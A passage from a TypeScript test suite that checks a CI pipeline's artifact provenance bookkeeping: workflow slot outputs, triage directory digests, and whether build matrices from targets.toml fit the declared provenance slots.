      expect(names).toEqual(['leg-report-linux-x86_64-otp27-1-1', 'report-linux-x86_64-otp27-1-1', 'report-j9-linux-x86_64-otpmin-1', 'report-perf-macos-arm64-otpmax-1']);
      // A slot naming another leg's bundle vouches for nothing.
      expect(entriesOf(run({ ...own, artifact: 'report-macos-arm64-otp28-1-1' })).map((e) => e.artifact)).not.toContain('report-macos-arm64-otp28-1-1');
      expect(readFileSync(join(dir, 'gh-out'), 'utf8')).toMatch(/^result=success$/m);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('the workflows: each gate leg records its bundle as `r<slot>`; the report jobs export their triage digests', () => {
    const gate = WF('gate.yml');
    const legs = job(gate, 'gate');
    const outs = [...legs.matchAll(/^ {6}r(\d+): (.*)$/gm)];
    expect(outs.map((m) => Number(m[1]))).toEqual(Array.from({ length: PROVENANCE_SLOTS.gate }, (_, i) => i));
    for (const [, i, expr] of outs) expect(expr).toBe(`\${{ matrix.slot == ${i} && steps.provenance-report.outputs.entry || '' }}`);
    const step = legs.indexOf('id: provenance-report');
    expect(step).toBeGreaterThan(legs.indexOf('scripts/governance/gate-result.ts'));
    expect(step).toBeLessThan(legs.indexOf('name: Upload report and failure bundles'));
    expect(legs).toContain("run: npx tsx scripts/provenance.ts record test-results '^(report|gate-result)\\.json$' test-results");
    const recorded = /PROVENANCE_ARTIFACT: (report-.*)/.exec(legs)![1];
    expect(legs).toContain(`name: Upload report and failure bundles\n        if: always()\n        uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2\n        with:\n          name: ${recorded}\n`);
    const result = job(gate, 'result');
    expect(result).toContain('J9_TRIAGE_PROVENANCE: ${{ needs.j9-report.outputs.triage_provenance }}');
    expect(result).toContain('PERF_TRIAGE_PROVENANCE: ${{ needs.perf.outputs.triage_provenance }}');
    for (const [f, kind] of [['report.yml', 'j9'], ['perf.yml', 'perf']] as const) {
      const yml = WF(f);
      expect(yml, f).toContain('value: ${{ jobs.report.outputs.triage_provenance }}');
      expect(job(yml, 'report'), f).toContain('triage_provenance: ${{ steps.report.outputs.triage_provenance }}');
      // What the report job digests is the directory it uploads, named `<dir>-<attempt>`.
      expect(yml, f).toContain('name: ${{ steps.report.outputs.triage_linux_x86_64 }}-${{ github.run_attempt }}');
      const src = readFileSync(join(ROOT, 'scripts', `${kind}-report.ts`), 'utf8');
      expect(src).toContain("output('triage_provenance', JSON.stringify(dirs.map((d) => digestTree(join(triageDir, d), `${d}-${attempt}`, TRIAGE_FILES))));");
    }
    expect(TRIAGE_FILES.test('test-results/report.json') && TRIAGE_FILES.test('test-results/gate-result.json') && !TRIAGE_FILES.test('playwright-report/index.html')).toBe(true);
  });

  test('the J9 report job digests each triage directory it writes, under its upload name', () => {
    const dir = tmp('j9-triage-');
    try {
      const art = join(dir, 'arts', 'j9-report-linux-x86_64-otpmin-1of1');
      mkdirSync(art, { recursive: true });
      const legReport = JSON.stringify({ suites: [], errors: [] });
      writeFileSync(join(art, 'report.json'), legReport);
      const entry = JSON.stringify({ artifact: 'j9-report-linux-x86_64-otpmin-1of1', files: { 'report.json': sha256(legReport) } });
      writeFileSync(join(dir, 'gh-out'), '');
      runScript('j9-report.ts', dir, {
        J9_MATRIX: JSON.stringify({ include: [{ target: 'linux-x86_64', runner: 'r', otp: 28, otp_role: 'min', grep: '@j9', shard: 1, shards: 1, name: 'J9 · linux', suite: 'j9', project: 'journeys', slot: 0 }] }),
        ARTIFACTS_DIR: join(dir, 'arts'),
        OUT_DIR: join(dir, 'out'),
        PROVENANCE: JSON.stringify({ isolated: JSON.stringify({ p0: entry }), unisolated: '{}' }),
        GITHUB_OUTPUT: join(dir, 'gh-out'),
        GITHUB_RUN_ATTEMPT: '2',
      });
      const out = readFileSync(join(dir, 'gh-out'), 'utf8');
      const tdir = /^triage_linux_x86_64=(.*)$/m.exec(out)?.[1];
      expect(tdir).toBeTruthy();
      const list = JSON.parse(/^triage_provenance=(.*)$/m.exec(out)![1]!) as ProvenanceEntry[];
      const root = join(dir, 'out', 'triage', tdir!);
      expect(list).toEqual([{ artifact: `${tdir}-2`, files: { 'test-results/gate-result.json': sha256(readFileSync(join(root, 'test-results', 'gate-result.json'))), 'test-results/report.json': sha256(readFileSync(join(root, 'test-results', 'report.json'))) } }]);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

// ── 4. matrix sizes against PROVENANCE_SLOTS ─────────────────────────────────────────────────────

test('every matrix targets.toml can produce fits the provenance slots its workflow declares', () => {
  // The outputs each producing job declares: exactly PROVENANCE_SLOTS of its kind, p0..p<n-1>.
  const declared: Array<[string, string, keyof typeof PROVENANCE_SLOTS, string]> = [
    ['gate.yml', 'gate', 'gate', 'p'],
    ['gate.yml', 'gate', 'gate', 'r'],
    ['j9.yml', 'canary', 'j9', 'p'],
    ['j9.yml', 'canary-unisolated', 'j9', 'p'],
    ['perf.yml', 'perf', 'perf', 'p'],
    ['perf.yml', 'perf-unisolated', 'perf', 'p'],
  ];
  for (const [f, id, kind, prefix] of declared) {
    const outs = [...job(WF(f), id).matchAll(new RegExp(`^ {6}${prefix}(\\d+): `, 'gm'))].map((m) => Number(m[1]));
    expect(outs, `${f} ${id} ${prefix}<slot>`).toEqual(Array.from({ length: PROVENANCE_SLOTS[kind] }, (_, i) => i));
  }
  // No other job declares slot outputs it would have to keep in step.
  for (const f of readdirSync(WFDIR).filter((x) => x.endsWith('.yml'))) {
    const yml = WF(f);
    for (const id of jobIds(yml)) {
      if (declared.some(([df, did]) => df === f && did === id)) continue;
      expect(job(yml, id), `${f} ${id}`).not.toMatch(/^ {6}[pr]0: \$\{\{ matrix\.slot/m);
    }
  }
  // The largest matrix of each kind, for every channel and cadence, from this checkout's targets.toml.
  const targets = loadTargets();
  const all = (channel: string) =>
    ({ channel, toolchains: { 'linux-x86_64': 'a', 'macos-arm64': 'b', 'macos-x86_64': 'c', 'windows-x86_64': 'd' }, otp: { 'min-major': 27, 'max-major': 28 }, assets: { a: {}, b: {}, c: {}, d: {} }, tag: 'v0.7.0' }) as unknown as Manifest;
  const sizes: Record<keyof typeof PROVENANCE_SLOTS, number[]> = { gate: [], j9: [], perf: [] };
  for (const channel of ['edge', 'nightly', 'release']) {
    sizes.gate.push(buildMatrix(all(channel), targets).length, buildPostPromotionMatrix(all(channel), targets).length);
  }
  for (const c of Cadence.options) {
    sizes.j9.push(buildJ9Matrix(all('release'), c, targets).length);
    sizes.perf.push(buildPerfMatrix(all('release'), c, targets).length);
  }
  for (const [kind, n] of Object.entries(sizes) as Array<[keyof typeof PROVENANCE_SLOTS, number[]]>) {
    expect(Math.max(...n), `${kind}: ${n.join(', ')}`).toBeLessThanOrEqual(PROVENANCE_SLOTS[kind]);
    expect(() => withSlots(Array.from({ length: Math.max(...n) }, () => ({})), kind)).not.toThrow();
  }
  expect(Math.max(...sizes.gate)).toBeGreaterThan(1);
  // A fast set's shard count (fast-set.yml callers, pr-gate.yml) fits the gate slots too.
  for (const f of readdirSync(WFDIR).filter((x) => x.endsWith('.yml'))) {
    const yml = WF(f);
    for (const m of yml.matchAll(/uses: \.\/\.github\/workflows\/fast-set\.yml\n {4}with:\n((?: {6}.*\n)+)/g)) {
      const shards = /\n?\s+shards: (\d+)\n/.exec(m[1]!)?.[1];
      expect(shards, f).toBeDefined();
      expect(Number(shards), f).toBeLessThanOrEqual(PROVENANCE_SLOTS.gate);
    }
    for (const m of yml.matchAll(/FAST_SHARDS: (\d+)/g)) expect(Number(m[1]), f).toBeLessThanOrEqual(PROVENANCE_SLOTS.gate);
  }
  // The result job's record for the largest of those matrices still fits the notices one step keeps
  // (lib/provenance.ts recordCommands throws past MAX_RECORD_PARTS, and no record trusts nothing):
  // every leg's report and triage bundle, the evaluated results, the J9 and perf report jobs' gate
  // results and triage files, the resolve artifacts and the handshake input, with long names.
  const d = sha256('x');
  const [g, j, p] = [Math.max(...sizes.gate), Math.max(...sizes.j9), Math.max(...sizes.perf)];
  const t = 'windows-x86_64';
  const run = '99999999999';
  const record: ProvenanceRecord = {
    run_attempt: 9,
    entries: [
      ...Array.from({ length: g }, (_, i) => ({ artifact: `leg-report-${t}-otp28-${i + 1}-9`, files: { 'report.json': d } })),
      ...Array.from({ length: g }, (_, i) => ({ artifact: `report-${t}-otp28-${i + 1}-9`, files: { 'test-results/report.json': d, 'test-results/gate-result.json': d } })),
      { artifact: 'gate-result-verdict-9', files: Object.fromEntries(Array.from({ length: g }, (_, i) => [`gate-result-${t}-otpmax-${i + 1}-9.json`, d])) },
      { artifact: 'gate-result-j9', files: Object.fromEntries(Array.from({ length: j }, (_, i) => [`gate-result-j9-adv-${t}-otpmax-${i + 1}.json`, d])) },
      { artifact: 'gate-result-perf', files: Object.fromEntries(Array.from({ length: p }, (_, i) => [`gate-result-perf-${t}-otpmax-${i + 1}.json`, d])) },
      ...['linux-x86_64', 'macos-arm64', 'macos-x86_64', t].flatMap((x) => ['j9', 'perf'].map((k) => ({ artifact: `report-${k}-${x}-otpmax-9`, files: { 'test-results/report.json': d, 'test-results/gate-result.json': d } }))),
      { artifact: `beamtalk-artifact-${run}-9`, files: { 'manifest.json': d } },
      { artifact: `beamtalk-manifest-${run}-9`, files: { 'manifest.json': d } },
      { artifact: 'handshake-input-9', files: { [HANDSHAKE_FILE]: d } },
    ],
  };
  expect(() => recordCommands(record), `a record for ${g} gate, ${j} J9 and ${p} perf legs`).not.toThrow();
  // slotEntries reads `r<slot>` apart from `p<slot>`.
  const e = { artifact: 'a', files: {} };
  expect([...slotEntries({ p0: JSON.stringify(e), r1: JSON.stringify(e) }, () => {}, 'r').keys()]).toEqual([1]);
});
